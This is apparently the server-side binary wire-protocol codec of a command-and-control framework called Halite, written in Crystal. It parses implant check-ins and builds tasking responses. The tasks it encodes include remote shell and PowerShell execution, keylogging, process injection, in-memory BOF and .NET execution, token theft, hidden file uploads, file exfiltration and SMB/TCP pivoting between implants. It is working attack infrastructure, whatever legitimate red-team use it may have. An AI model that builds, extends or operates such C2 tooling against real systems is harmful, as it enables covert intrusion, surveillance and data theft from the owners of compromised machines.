require "json"
require "base64"
require "./models"
require "./builder" # Builder.payload_file: inject tasks read their blob from disk

module Halite
  # Binary wire protocol v1 codec, server side — mirrors implant/src/wire.h
  # and implant/src/wire.c. Implant <-> server only; the REST/WS API stays
  # JSON. One frame per HTTP body / DNS query stream:
  #
  #   header (9 bytes, little-endian):
  #     magic  "HLT"      3 bytes
  #     version = 1       1 byte
  #     kind               1 byte  (1 = check-in, 2 = response)
  #     body length       u32 LE
  #   body: a stream of TLV records:
  #     tag                1 byte
  #     value length       u32 LE
  #     value              len bytes
  #
  # Nested records (os_info, task, result, upload, ack) are bare TLV
  # streams in the value — build them with their own Writer and pass its
  # to_slice to put_tlv (the C codec's begin/end pair does the same thing
  # with a patch-up); parse them with a fresh Reader. Unknown tags are
  # skipped by length on both sides. All integers are little-endian.
  module Wire
    class Error < Exception; end

    HEADER_LEN    =    9 # magic(3) + version(1) + kind(1) + body len u32
    VERSION       = 1_u8
    KIND_CHECKIN  = 1_u8
    KIND_RESPONSE = 2_u8

    # ---- check-in body tags ------------------------------------------------

    CI_AGENT_ID   = 0x01_u8 # str: agent id (minted key rides with it)
    CI_KEY        = 0x02_u8 # str: agent key
    CI_PAYLOAD_ID = 0x03_u8 # u64: baked-in payload build id (first hit)
    CI_OS_INFO    = 0x04_u8 # nested os_info record (OS_* sub-tags)
    CI_UPLOAD     = 0x10_u8 # nested upload record (UP_* sub-tags)
    CI_RESULT     = 0x20_u8 # nested result record (RES_* sub-tags);
    # repeatable (one per completed task)
    CI_RELAY = 0x40_u8 # nested relay record (REL_* sub-tags);
    # repeatable (one per relayed child check-in
    # frame) - beacon->beacon pivot

    # ---- response body tags ------------------------------------------------

    RS_SLEEP    = 0x01_u8 # u32: sleep seconds (server clamps)
    RS_JITTER   = 0x02_u8 # u32: jitter percent
    RS_AGENT_ID = 0x03_u8 # str: issued on first check-in
    RS_KEY      = 0x04_u8 # str: issued on first check-in
    RS_TASK     = 0x10_u8 # nested task record (TK_* sub-tags);
    # repeatable (one per dispatched task)
    RS_ACK   = 0x20_u8 # nested upload ack (ACK_* sub-tags); repeatable
    RS_ERROR = 0x30_u8 # str: human-readable error
    RS_RELAY = 0x40_u8 # nested relay record (REL_* sub-tags); repeatable,
    # pairs each CI_RELAY with the child's complete
    # response frame

    # ---- relay nested sub-tags (pivot; shared by CI_RELAY / RS_RELAY) -------

    REL_ID    = 0x01_u8 # u64: relay slot id (parent-assigned)
    REL_FRAME = 0x02_u8 # raw: one COMPLETE nested Halite frame (the 9-byte
    # header included), so either side can run its
    # ordinary frame parser on it

    # ---- os_info nested sub-tags (order pinned; mirrored in tasks.c) -------

    OS_HOSTNAME  = 0x01_u8 # str
    OS_USERNAME  = 0x02_u8 # str
    OS_NAME      = 0x03_u8 # str: compact OS description
    OS_ARCH      = 0x04_u8 # str: "x64" / "x86" / "other"
    OS_PID       = 0x05_u8 # u32
    OS_PPID      = 0x06_u8 # u32
    OS_EXE       = 0x07_u8 # str: full module path
    OS_UPTIME    = 0x08_u8 # u64: seconds since boot
    OS_INTEGRITY = 0x09_u8 # str: token integrity level; appended last —
    # older implants omit it (key stays absent)

    # ---- result nested sub-tags ---------------------------------------------

    RES_TASK_ID  = 0x01_u8 # u64
    RES_STATUS   = 0x02_u8 # u8: RESULT_DONE / RESULT_FAILED
    RES_EXIT     = 0x03_u8 # i32; present only when exit code >= 0
    RES_STDOUT   = 0x04_u8 # str
    RES_STDERR   = 0x05_u8 # str
    RES_DATA     = 0x06_u8 # raw bytes (download payload)
    RES_FILENAME = 0x07_u8 # str: name for the RES_DATA payload when a BOF
    # exfiltrated a file through the CALLBACK_FILE* shims (implant/src/bof.c);
    # the download task's name comes from the task's path arg instead.
    # Older implants omit it.

    RESULT_DONE   = 1_u8
    RESULT_FAILED = 2_u8

    # ---- upload nested record (check-in side) -------------------------------

    UP_TASK_ID = 0x01_u8 # u64
    UP_OFFSET  = 0x02_u8 # u64: byte offset of this slice
    UP_TOTAL   = 0x03_u8 # u64: total file size
    UP_DATA    = 0x04_u8 # raw bytes: this slice

    # ---- upload ack nested record (response side) ---------------------------

    ACK_TASK_ID  = 0x01_u8 # u64
    ACK_STATUS   = 0x02_u8 # u8: ACK_STATUS_*
    ACK_RECEIVED = 0x03_u8 # u64: bytes the server currently holds

    ACK_STATUS_RECEIVED = 1_u8
    ACK_STATUS_COMPLETE = 2_u8

    # ---- task nested record (response side) ---------------------------------

    TK_TASK_ID = 0x01_u8 # u64
    TK_TYPE    = 0x02_u8 # u8: task type (TASK_* codes below)
    TK_PATH    = 0x03_u8 # str: primary string (path / command)
    TK_ARG     = 0x04_u8 # str, repeatable: extra arguments
    TK_DATA    = 0x05_u8 # raw bytes: file content to write
    TK_FLAGS   = 0x06_u8 # u32: UPLOAD_OVERWRITE / SCREENSHOT_JPEG bits
    TK_PID     = 0x07_u8 # u32
    TK_SECONDS = 0x08_u8 # u32 (sleep task)
    TK_JITTER  = 0x09_u8 # u32
    TK_QUALITY = 0x0a_u8 # u32: screenshot quality 1-100

    # Flag bits carried in TK_FLAGS
    UPLOAD_OVERWRITE = 0x01_u32 # upload: clobber an existing file
    UPLOAD_HIDDEN    = 0x02_u32 # upload: mark the written file hidden
    SCREENSHOT_JPEG  = 0x02_u32 # screenshot: JPEG (default PNG)
    # Pivot reuses TK_FLAGS per task type: no bit means the legacy TCP
    # listener, while SMB selects the named-pipe listener. ALLOW_ALL is the
    # optional Everyone ACL for the pipe server.
    PIVOT_SMB       = 0x02_u32
    PIVOT_ALLOW_ALL = 0x01_u32

    # Task type codes = 0-based index into the implant's wire.h enum; the
    # order is pinned by models.cr TASK_TYPES and must stay in sync with
    # wire.h's wire_task_type. New types are appended LAST so the
    # sleep/kill/inject codes stay stable for older implants.
    TASK_TYPES = %w[sysinfo shell powershell exec dir enum_dir type download
      upload ps privs cd screenshot spawn spawnas sleep kill
      inject killproc del keylog pivot bof dotnet token]

    TASK_SYSINFO    =  0_u8
    TASK_SHELL      =  1_u8
    TASK_POWERSHELL =  2_u8
    TASK_EXEC       =  3_u8
    TASK_DIR        =  4_u8
    TASK_ENUM_DIR   =  5_u8
    TASK_TYPE       =  6_u8
    TASK_DOWNLOAD   =  7_u8
    TASK_UPLOAD     =  8_u8
    TASK_PS         =  9_u8
    TASK_PRIVS      = 10_u8
    TASK_CD         = 11_u8
    TASK_SCREENSHOT = 12_u8
    TASK_SPAWN      = 13_u8
    TASK_SPAWNAS    = 14_u8
    TASK_SLEEP      = 15_u8
    TASK_KILL       = 16_u8
    TASK_INJECT     = 17_u8
    TASK_KILLPROC   = 18_u8
    TASK_DEL        = 19_u8
    TASK_KEYLOG     = 20_u8
    TASK_PIVOT      = 21_u8
    TASK_BOF        = 22_u8
    TASK_DOTNET     = 23_u8
    TASK_TOKEN      = 24_u8
    TASK_COUNT      = 25_u8

    TASK_INVALID = 0xff_u8 # type sentinel: absent / out of range

    def self.task_type_name(type : Int) : String?
      return nil unless 0 <= type < TASK_TYPES.size
      TASK_TYPES[type]
    end

    # ---- framing -------------------------------------------------------------

    # Strict frame validation (mirrors wire_frame_parse): buf must be exactly
    # a whole frame — right magic, right version, declared body length equal
    # to the remaining bytes. Returns {kind, body} pointing into buf; raises
    # Error otherwise.
    def self.parse_frame(buf : Slice(UInt8)) : {UInt8, Slice(UInt8)}
      raise Error.new("frame too short") if buf.bytesize < HEADER_LEN
      if buf[0]? != 'H'.ord.to_u8 || buf[1]? != 'L'.ord.to_u8 || buf[2]? != 'T'.ord.to_u8
        raise Error.new("bad magic")
      end
      raise Error.new("bad wire version #{buf[3]}") unless buf[3]? == VERSION
      decl = get_u32(buf[5, 4])
      unless decl.to_u64 == (buf.bytesize - HEADER_LEN).to_u64
        raise Error.new("body length mismatch: declared #{decl}, have #{buf.bytesize - HEADER_LEN}")
      end
      {buf[4], buf[HEADER_LEN, decl.to_i]}
    end

    # Wraps a body in a 9-byte frame header (mirrors wire_frame).
    def self.frame(kind : UInt8, body : Slice(UInt8)) : Bytes
      io = IO::Memory.new
      io << "HLT"
      io.write_byte VERSION
      io.write_byte kind
      io.write_bytes body.bytesize.to_u32, IO::ByteFormat::LittleEndian
      io.write body
      io.to_slice
    end

    # ---- strict-width value getters ------------------------------------------

    # Mirror the implant's wire_get_*: the value length must match the
    # integer width exactly; raises Error otherwise.

    def self.get_u8(v : Slice(UInt8)) : UInt8
      raise Error.new("u8 value must be exactly 1 byte, got #{v.bytesize}") unless v.bytesize == 1
      v[0]
    end

    def self.get_u32(v : Slice(UInt8)) : UInt32
      unless v.bytesize == 4
        raise Error.new("u32 value must be exactly 4 bytes, got #{v.bytesize}")
      end
      v[0].to_u32 | (v[1].to_u32 << 8) | (v[2].to_u32 << 16) | (v[3].to_u32 << 24)
    end

    def self.get_u64(v : Slice(UInt8)) : UInt64
      unless v.bytesize == 8
        raise Error.new("u64 value must be exactly 8 bytes, got #{v.bytesize}")
      end
      get_u32(v[0, 4]).to_u64 | (get_u32(v[4, 4]).to_u64 << 32)
    end

    def self.get_i32(v : Slice(UInt8)) : Int32
      get_u32(v).to_i32! # two's-complement reinterpret, mirrors the C getter
    end

    # Copies value bytes into a fresh String (no UTF-8 validation; the
    # implant emits UTF-8 but agent-supplied fields may carry anything).
    def self.str(v : Slice(UInt8)) : String
      String.new(v)
    end

    # ---- writer ---------------------------------------------------------------

    # Append-only TLV writer (mirrors wire_writer). Nested records: build
    # the inner record with its own Writer and pass its to_slice to put_tlv.
    class Writer
      def initialize
        @io = IO::Memory.new
      end

      def put_tlv(tag : UInt8, val : Slice(UInt8))
        raise Error.new("value too large for u32 length") if val.bytesize > UInt32::MAX
        write_header tag, val.bytesize
        @io.write val
      end

      def put_bytes(tag : UInt8, val : Slice(UInt8))
        put_tlv tag, val
      end

      def put_str(tag : UInt8, val : String)
        put_tlv tag, val.to_slice
      end

      def put_u8(tag : UInt8, val : UInt8)
        write_header tag, 1
        @io.write_byte val
      end

      def put_u32(tag : UInt8, val : UInt32)
        write_header tag, 4
        @io.write_bytes val, IO::ByteFormat::LittleEndian
      end

      def put_u64(tag : UInt8, val : UInt64)
        write_header tag, 8
        @io.write_bytes val, IO::ByteFormat::LittleEndian
      end

      def put_i32(tag : UInt8, val : Int32)
        put_u32 tag, val.to_u32! # two's-complement wrap, mirrors the C writer
      end

      # Flat bytes of everything written so far.
      def to_slice : Bytes
        @io.to_slice
      end

      private def write_header(tag : UInt8, len : Int)
        @io.write_byte tag
        @io.write_bytes len.to_u32, IO::ByteFormat::LittleEndian
      end
    end

    # ---- reader ----------------------------------------------------------------

    # Streaming TLV reader (mirrors wire_reader). Values point into the
    # source buffer (no copies); parse nested records with a fresh Reader
    # over the value slice.
    class Reader
      def initialize(@buf : Bytes)
      end

      # Yields (tag, value) per record; raises Error on truncation. Unknown
      # tags are yielded like any other — callers skip them.
      def each(&)
        pos = 0
        while pos < @buf.bytesize
          if @buf.bytesize - pos < 5
            raise Error.new("truncated TLV header at offset #{pos}")
          end
          vlen = Wire.get_u32(@buf[pos + 1, 4])
          if vlen.to_u64 > (@buf.bytesize - pos - 5).to_u64
            raise Error.new("truncated TLV value at offset #{pos}")
          end
          yield @buf[pos], @buf[pos + 5, vlen]
          pos += 5 + vlen.to_i32
        end
      end
    end

    # ---- check-in parsing (protocol level) ------------------------------------

    # A parsed check-in frame body. Identity fields are optional (a first
    # check-in carries payload_id instead of agent_id/key); *results* are in
    # arrival order; *upload* is the chunked-upload slice this check-in
    # carries, if any.
    record Checkin,
      agent_id : String?,
      key : String?,
      payload_id : UInt64?,
      os_info : JSON::Any?,
      results : Array(JSON::Any),
      upload : UploadSlice?

    # One slice of a chunked result upload: *data* are the bytes of the
    # serialized result record (a RES_* TLV stream, no CI_RESULT wrapper)
    # at *offset*, out of *total*.
    record UploadSlice, task_id : Int64, offset : Int64, total : Int64, data : Bytes

    # Upload ack (response side); *status* is ACK_STATUS_RECEIVED or
    # ACK_STATUS_COMPLETE, *received* is the byte count the server holds.
    record UploadAck, task_id : Int64, status : UInt8, received : Int64

    # One CI_RELAY / RS_RELAY nested record: *rel_id* is the parent-assigned
    # relay slot id, *frame* is a COMPLETE nested Halite frame (9-byte header
    # included) — the child implant's check-in (CI_RELAY) or the child's
    # response frame the parent must write back (RS_RELAY).
    record RelayRecord, rel_id : Int64, frame : Bytes

    # Parses a check-in body for CI_RELAY records ONLY (the pivot pre-pass
    # routes.cr process_checkin runs before the normal parse; parse_checkin
    # itself skips 0x40 as an unknown tag, so mixed check-ins — the parent's
    # own records plus relayed child frames — need no Checkin change). Each
    # frame points into *body*; keep it alive while the records are used.
    # Malformed REL_ID/REL_FRAME sub-TLVs skip that record (a bad child
    # frame must not kill the parent's session).
    def self.parse_relays(body : Slice(UInt8)) : Array(RelayRecord)
      relays = [] of RelayRecord
      Reader.new(body).each do |tag, val|
        next unless tag == CI_RELAY
        rel_id = nil
        frame = nil
        begin
          Reader.new(val).each do |inner_tag, inner_val|
            case inner_tag
            when REL_ID
              # A wrong-width REL_ID skips the whole record (the parent's
              # own session is unaffected); values above Int64::MAX clamp
              # to nil for the same reason.
              begin
                u = get_u64(inner_val)
                rel_id = u <= Int64::MAX.to_u64 ? u.to_i64 : nil
              rescue Error
              end
            when REL_FRAME then frame = inner_val
            end
          end
        rescue Error
          # A truncated/malformed inner TLV stream skips that record only
          # (the per-record tolerance promised above); the OUTER walk is
          # already proven well-formed — parse_checkin walked the same
          # body successfully before this runs.
          rel_id = nil
          frame = nil
        end
        relays << RelayRecord.new(rel_id.to_i64!, frame) if rel_id && frame
      end
      relays
    end

    # Parses a check-in body (the value of a KIND_CHECKIN frame). Raises
    # Error on a malformed TLV stream; unknown tags are skipped.
    def self.parse_checkin(body : Slice(UInt8)) : Checkin
      agent_id = nil
      key = nil
      payload_id = nil
      os_info = nil
      results = [] of JSON::Any
      upload = nil
      Reader.new(body).each do |tag, val|
        case tag
        when CI_AGENT_ID   then agent_id = str(val)
        when CI_KEY        then key = str(val)
        when CI_PAYLOAD_ID then payload_id = get_u64(val)
        when CI_OS_INFO    then os_info = os_info_json(val)
        when CI_RESULT     then results << result_json(val)
        when CI_UPLOAD     then upload = upload_slice(val)
        end
      end
      Checkin.new(agent_id, key, payload_id, os_info, results, upload)
    end

    # OS_* sub-TLVs -> the JSON object shape the REST API / agents.os_info
    # column have always used (key names pinned by docs/protocol.md).
    def self.os_info_json(rec : Slice(UInt8)) : JSON::Any
      h = {} of String => JSON::Any
      Reader.new(rec).each do |tag, val|
        case tag
        when OS_HOSTNAME  then h["hostname"] = JSON::Any.new(str(val))
        when OS_USERNAME  then h["username"] = JSON::Any.new(str(val))
        when OS_NAME      then h["os"] = JSON::Any.new(str(val))
        when OS_ARCH      then h["arch"] = JSON::Any.new(str(val))
        when OS_PID       then h["pid"] = JSON::Any.new(get_u32(val).to_i64)
        when OS_PPID      then h["ppid"] = JSON::Any.new(get_u32(val).to_i64)
        when OS_EXE       then h["exe"] = JSON::Any.new(str(val))
        when OS_UPTIME    then h["uptime_seconds"] = JSON::Any.new(get_u64(val).to_i64!)
        when OS_INTEGRITY then h["integrity"] = JSON::Any.new(str(val))
        end
      end
      JSON::Any.new(h)
    end

    # RES_* sub-TLVs -> the JSON object shape ingest_result() consumes
    # (task_id/status/exit_code/stdout/stderr/filename/data_b64). RES_DATA
    # is raw bytes on the wire; base64 is a REST/DB-column concern only.
    def self.result_json(rec : Slice(UInt8)) : JSON::Any
      h = {} of String => JSON::Any
      task_id = nil
      Reader.new(rec).each do |tag, val|
        case tag
        when RES_TASK_ID then task_id = get_u64(val)
        when RES_STATUS
          h["status"] = JSON::Any.new(get_u8(val) == RESULT_FAILED ? "failed" : "done")
        when RES_EXIT     then h["exit_code"] = JSON::Any.new(get_i32(val).to_i64)
        when RES_STDOUT   then h["stdout"] = JSON::Any.new(str(val))
        when RES_STDERR   then h["stderr"] = JSON::Any.new(str(val))
        when RES_FILENAME then h["filename"] = JSON::Any.new(str(val))
        when RES_DATA     then h["data_b64"] = JSON::Any.new(Base64.strict_encode(val))
        end
      end
      h["task_id"] = JSON::Any.new(task_id.to_i64!) if task_id
      JSON::Any.new(h)
    end

    # UP_* sub-TLVs -> one upload slice. Absent UP_DATA is an empty slice
    # (the implant never sends one; tolerating it keeps resync simple).
    # Returns nil when the identity fields (task_id/offset/total) are absent.
    def self.upload_slice(rec : Slice(UInt8)) : UploadSlice?
      task_id = nil
      offset = nil
      total = nil
      data = Bytes.empty
      Reader.new(rec).each do |tag, val|
        case tag
        when UP_TASK_ID then task_id = get_u64(val).to_i64!
        when UP_OFFSET  then offset = get_u64(val).to_i64!
        when UP_TOTAL   then total = get_u64(val).to_i64!
        when UP_DATA    then data = val
        end
      end
      return nil unless task_id && offset && total
      UploadSlice.new(task_id, offset, total, data)
    end

    # REST task type name -> wire task code, or nil when unknown.
    def self.task_type_code(type : String) : UInt8?
      TASK_TYPES.index(type).try(&.to_u8)
    end

    # A task-arg integer -> wire u32. Creation-time validation
    # (api.cr validate_task_args) pins the documented ranges; the clamp
    # is the defensive second line — a hand-edited or pre-validation DB
    # row must not wrap into a garbage wire value. NB: Crystal's
    # `to_u32!` WRAPS on overflow (it does not raise), so the old
    # `as_i!.to_u32!` path turned an out-of-range arg into a silently
    # different number on the wire.
    private def self.arg_u32(value : Int) : UInt32
      value.clamp(0_i64, UInt32::MAX.to_i64).to_u32
    end

    # ---- response building -----------------------------------------------------

    # Parsed response frame (spec helper + implant-parity checks): the
    # tasks/relays slices point into *body*, which must outlive them.
    record ResponseInfo,
      sleep : Int32?,
      jitter : Int32?,
      agent_id : String?,
      key : String?,
      tasks : Array(Bytes),
      acks : Array(UploadAck),
      relays : Array(RelayRecord),
      error : String?

    # Builds a framed KIND_RESPONSE body. *issued* carries the agent id +
    # key minted at registration (RS_AGENT_ID/RS_KEY); *ack* the upload
    # acknowledgment; *relays* the RS_RELAY records wrapping each relayed
    # child's complete response frame (beacon->beacon pivot). Task records
    # follow the args->TK_* mapping in task_record(); unknown task types go
    # out as TASK_INVALID (the implant reports them failed, like the JSON
    # path did).
    def self.build_response(sleep : Int32, jitter : Int32, tasks : Array(Task),
                            ack : UploadAck? = nil,
                            issued : {String, String}? = nil,
                            relays : Array(RelayRecord) = [] of RelayRecord) : Bytes
      body = Writer.new
      body.put_u32 RS_SLEEP, Math.max(0, sleep).to_u32
      body.put_u32 RS_JITTER, Math.max(0, jitter).to_u32
      if issued
        body.put_str RS_AGENT_ID, issued[0]
        body.put_str RS_KEY, issued[1]
      end
      tasks.each { |task| body.put_tlv RS_TASK, task_record(task) }
      if ack
        rec = Writer.new
        rec.put_u64 ACK_TASK_ID, ack.task_id.to_u64
        rec.put_u8 ACK_STATUS, ack.status
        rec.put_u64 ACK_RECEIVED, ack.received.to_u64
        body.put_tlv RS_ACK, rec.to_slice
      end
      relays.each do |relay|
        rec = Writer.new
        rec.put_u64 REL_ID, relay.rel_id.to_u64
        rec.put_tlv REL_FRAME, relay.frame
        body.put_tlv RS_RELAY, rec.to_slice
      end
      frame(KIND_RESPONSE, body.to_slice)
    end

    # One Task -> a nested task record (TK_* sub-TLVs). Only fields the
    # task type actually consumes are written; absent optional args stay
    # absent (the implant treats absence as NULL / its own default, and
    # fails the task gracefully when a required one is missing — same as
    # the old JSON path, which shipped the raw args through).
    def self.task_record(task : Task) : Bytes
      w = Writer.new
      w.put_u64 TK_TASK_ID, task.id.to_u64
      w.put_u8 TK_TYPE, task_type_code(task.type) || TASK_INVALID
      if (args = task.args.as_h?)
        path = args["path"]?.try &.as_s?
        command = args["command"]?.try &.as_s?
        case task.type
        when "shell", "powershell"
          w.put_str TK_PATH, command if command
        when "exec", "spawn"
          w.put_str TK_PATH, path if path
          put_arg_list w, args["args"]?
        when "dir", "enum_dir", "type", "cd", "download", "del"
          w.put_str TK_PATH, path if path
        when "upload"
          w.put_str TK_PATH, path if path
          if (b64 = args["data_b64"]?.try &.as_s?)
            begin
              w.put_tlv TK_DATA, Base64.decode_string(b64).to_slice
            rescue Base64::Error | ArgumentError
              # Bad base64 in args: ship the task without data; the implant
              # fails it (empty upload) rather than the server rejecting
              # the whole response frame.
            end
          end
          flags = 0_u32
          flags |= UPLOAD_OVERWRITE if args["overwrite"]?.try &.as_bool?
          flags |= UPLOAD_HIDDEN if args["hidden"]?.try &.as_bool?
          w.put_u32 TK_FLAGS, flags unless flags == 0_u32
        when "screenshot"
          flags = 0_u32
          flags |= SCREENSHOT_JPEG if args["format"]?.try &.as_s? == "jpeg"
          w.put_u32 TK_FLAGS, flags unless flags == 0_u32
          if (q = args["quality"]?.try &.as_i64?)
            w.put_u32 TK_QUALITY, arg_u32(q)
          end
        when "spawnas"
          if (pid = args["pid"]?.try &.as_i64?)
            w.put_u32 TK_PID, arg_u32(pid)
          end
          w.put_str TK_PATH, path if path
          put_arg_list w, args["args"]?
        when "killproc"
          if (pid = args["pid"]?.try &.as_i64?)
            w.put_u32 TK_PID, arg_u32(pid)
          end
        when "keylog"
          # args.action rides TK_PATH (the primary-string slot, like
          # inject's method). The auto-flush interval REUSES TK_SECONDS
          # and the buffer cap REUSES TK_QUALITY: plain u32 slots the
          # implant interprets per task type, so no new tags are needed
          # (docs/protocol.md "Task types" maps this out).
          if (action = args["action"]?.try &.as_s?)
            w.put_str TK_PATH, action
          end
          if (interval = args["interval"]?.try &.as_i64?)
            w.put_u32 TK_SECONDS, arg_u32(interval)
          end
          if (max = args["max"]?.try &.as_i64?)
            w.put_u32 TK_QUALITY, arg_u32(max)
          end
        when "pivot"
          # TCP keeps its original mapping: bind in TK_PATH and port in
          # TK_PID. SMB uses TK_PATH for the complete pipe path and the
          # per-task PIVOT_SMB/PIVOT_ALLOW_ALL bits in TK_FLAGS; no new wire
          # tags are needed. An absent type is TCP for old queued tasks.
          requested_type = args["type"]?.try &.as_s?
          type = requested_type || (args["pipe"]?.try(&.as_s?) ? "smb" : "tcp")
          if type == "smb"
            if (pipe = args["pipe"]?.try &.as_s?)
              w.put_str TK_PATH, pipe
            end
            # Keep the endpoint in the legacy primary-string slot and carry
            # the selector as an argument too. Implants accepting either the
            # typed string form or the flag form therefore behave identically.
            w.put_str TK_ARG, "smb"
            flags = PIVOT_SMB
            if args["allow_all"]?.try &.as_bool?
              w.put_str TK_ARG, "allow_all"
              flags |= PIVOT_ALLOW_ALL
            end
            w.put_u32 TK_FLAGS, flags
          else
            if (bind = args["bind"]?.try &.as_s?)
              w.put_str TK_PATH, bind
            end
            if (port = args["port"]?.try &.as_i64?)
              w.put_u32 TK_PID, arg_u32(port)
            end
            # Untyped tasks are the legacy wire format. An explicit typed TCP
            # task carries its selector without changing bind/port slots.
            w.put_str TK_ARG, "tcp" if requested_type == "tcp"
          end
        when "sleep"
          if (secs = args["seconds"]?.try &.as_i64?)
            w.put_u32 TK_SECONDS, arg_u32(secs)
          end
          if (jit = args["jitter"]?.try &.as_i64?)
            w.put_u32 TK_JITTER, arg_u32(jit)
          end
        when "inject"
          if (method = args["method"]?.try &.as_s?)
            w.put_str TK_PATH, method
          end
          if (pid = args["pid"]?.try &.as_i64?)
            w.put_u32 TK_PID, arg_u32(pid)
          end
          # The blob to inject rides as raw bytes. Task creation pins
          # exactly ONE source (routes.cr validate_inject_args):
          #   - payload_id: read that payload's built 'bin' artifact
          #     from the build dir, or
          #   - data_b64: a blob file the client uploaded (same flow
          #     as upload).
          # Resolving at dispatch keeps args small and stable in the
          # DB (the client matches task events by args). A missing
          # file or bad base64 just omits TK_DATA; the implant fails
          # the task gracefully rather than the whole response frame.
          if (payload_id = args["payload_id"]?.try &.as_i64?)
            artifact = Builder.payload_file(payload_id, "bin")
            w.put_tlv TK_DATA, File.read(artifact).to_slice if File.file?(artifact)
          elsif (b64 = args["data_b64"]?.try &.as_s?)
            begin
              w.put_tlv TK_DATA, Base64.decode_string(b64).to_slice
            rescue Base64::Error | ArgumentError
              # Bad base64: ship the task without data.
            end
          end
        when "bof"
          # The COFF object rides as raw bytes (the implant's BOF loader,
          # implant/src/bof.c, runs it). Task creation pins exactly ONE
          # source (routes.cr validate_bof_args):
          #   - bof_id: read that stored object's bytes from the bofs
          #     table, or
          #   - data_b64: an object file the client uploaded inline.
          # Same dispatch-time resolution as inject: args stay small and
          # stable in the DB (the client matches task events by args). A
          # missing row or bad base64 just omits TK_DATA; the implant
          # fails the task gracefully rather than the whole response
          # frame. argv rides the repeated TK_ARG list.
          if (bof_id = args["bof_id"]?.try &.as_i64?)
            if (bytes = Halite.store.bof_bytes(bof_id))
              w.put_tlv TK_DATA, bytes.to_slice
            end
          elsif (b64 = args["data_b64"]?.try &.as_s?)
            begin
              w.put_tlv TK_DATA, Base64.decode_string(b64).to_slice
            rescue Base64::Error | ArgumentError
              # Bad base64: ship the task without data.
            end
          end
          # The bof_pack schema rides TK_PATH (the dotnet-mode precedent:
          # a plain per-task-type slot): one char per TK_ARG (z/Z/i/s/b)
          # selecting how the implant packs each argument into the datap
          # blob (implant/src/bof.c). Absent = every argument is a string
          # field (the pre-typed-args behavior); older implants ignore
          # TK_PATH here the same way.
          if (format = args["format"]?.try &.as_s?) && !format.empty?
            w.put_str TK_PATH, format
          end
          put_arg_list w, args["args"]?
        when "dotnet"
          # The .NET file rides as raw bytes (the implant's executors,
          # implant/src/dotnet.c, run it inline under a hosted .NET
          # Framework runtime or as a spawned process). The execution
          # mode rides TK_PATH (the primary-string slot — the keylog/
          # pivot precedent: a plain per-task-type slot, no new tags).
          # Task creation pins exactly ONE source (routes.cr
          # validate_dotnet_args):
          #   - dotnet_id: read that stored file's bytes from the dotnets
          #     table, or
          #   - data_b64: a file the client uploaded inline.
          # Same dispatch-time resolution as bof/inject: args stay small
          # and stable in the DB (the client matches task events by
          # args). A missing row or bad base64 just omits TK_DATA; the
          # implant fails the task gracefully rather than the whole
          # response frame. The TK_DATA TLV length IS the file size the
          # implant writes, so no separate size field is needed.
          if (mode = args["mode"]?.try &.as_s?)
            w.put_str TK_PATH, mode
          end
          if (dotnet_id = args["dotnet_id"]?.try &.as_i64?)
            if (bytes = Halite.store.dotnet_bytes(dotnet_id))
              w.put_tlv TK_DATA, bytes.to_slice
            end
          elsif (b64 = args["data_b64"]?.try &.as_s?)
            begin
              w.put_tlv TK_DATA, Base64.decode_string(b64).to_slice
            rescue Base64::Error | ArgumentError
              # Bad base64: ship the task without data.
            end
          end
          put_arg_list w, args["args"]?
        when "token"
          # Token vault (implant/src/token.c; docs/protocol.md "Token
          # vault"): the subcommand rides TK_PATH (the keylog precedent),
          # the slot/pid REUSES TK_PID — 1-based slots, 0 meaning absent
          # like every other numeric task field — and an optional steal
          # label rides the first TK_ARG slot.
          if (action = args["action"]?.try &.as_s?)
            w.put_str TK_PATH, action
          end
          if (num = args["pid"]?.try &.as_i64? || args["slot"]?.try &.as_i64?)
            w.put_u32 TK_PID, arg_u32(num)
          end
          if (label = args["label"]?.try &.as_s?)
            w.put_str TK_ARG, label
          end
        end
        # sysinfo/ps/privs/kill take no args.
      end
      w.to_slice
    end

    # A JSON args list -> repeated TK_ARG strings. Non-string entries are
    # coerced to their JSON text (the old JSON path handed them to the
    # implant as raw JSON values; strings are the documented contract).
    private def self.put_arg_list(w : Writer, val : JSON::Any?) : Nil
      return unless val
      if (arr = val.as_a?)
        arr.each do |a|
          if (s = a.as_s?)
            w.put_str TK_ARG, s
          else
            w.put_str TK_ARG, JSON.build { |b| a.to_json(b) }
          end
        end
      end
    end

    # A KIND_RESPONSE frame carrying only RS_ERROR — the check-in path's
    # 4xx/5xx reply (the implant logs it and keeps beaconing).
    def self.error_frame(message : String) : Bytes
      w = Writer.new
      w.put_str RS_ERROR, message
      frame(KIND_RESPONSE, w.to_slice)
    end

    # Parses a full response frame (header + body). Raises Error when the
    # frame is malformed or is not a response. See ResponseInfo for the
    # buffer-lifetime contract.
    def self.parse_checkin_reply(body : Slice(UInt8)) : ResponseInfo
      kind, payload = parse_frame(body)
      unless kind == KIND_RESPONSE
        raise Error.new("expected a response frame, got kind #{kind}")
      end
      sleep = nil
      jitter = nil
      agent_id = nil
      key = nil
      error = nil
      tasks = [] of Bytes
      acks = [] of UploadAck
      relays = [] of RelayRecord
      Reader.new(payload).each do |tag, val|
        case tag
        when RS_SLEEP    then sleep = get_u32(val).to_i32
        when RS_JITTER   then jitter = get_u32(val).to_i32
        when RS_AGENT_ID then agent_id = str(val)
        when RS_KEY      then key = str(val)
        when RS_TASK     then tasks << val
        when RS_ERROR    then error = str(val)
        when RS_RELAY
          # Same sub-TLV shape as a CI_RELAY record (docs/protocol.md
          # "Pivoting"): REL_ID + the child's complete response frame.
          rel_id = nil
          frame = nil
          Reader.new(val).each do |inner_tag, inner_val|
            case inner_tag
            when REL_ID
              u = get_u64(inner_val)
              rel_id = u <= Int64::MAX.to_u64 ? u.to_i64 : nil
            when REL_FRAME then frame = inner_val
            end
          end
          relays << RelayRecord.new(rel_id.to_i64!, frame) if rel_id && frame
        when RS_ACK
          ack_task = nil
          ack_status = nil
          ack_received = nil
          Reader.new(val).each do |inner_tag, inner_val|
            case inner_tag
            when ACK_TASK_ID  then ack_task = get_u64(inner_val).to_i64
            when ACK_STATUS   then ack_status = get_u8(inner_val)
            when ACK_RECEIVED then ack_received = get_u64(inner_val).to_i64
            end
          end
          if ack_task && ack_status && ack_received
            acks << UploadAck.new(ack_task, ack_status.not_nil!, ack_received.not_nil!)
          end
        end
      end
      ResponseInfo.new(sleep, jitter, agent_id, key, tasks, acks, relays, error)
    end
  end
end
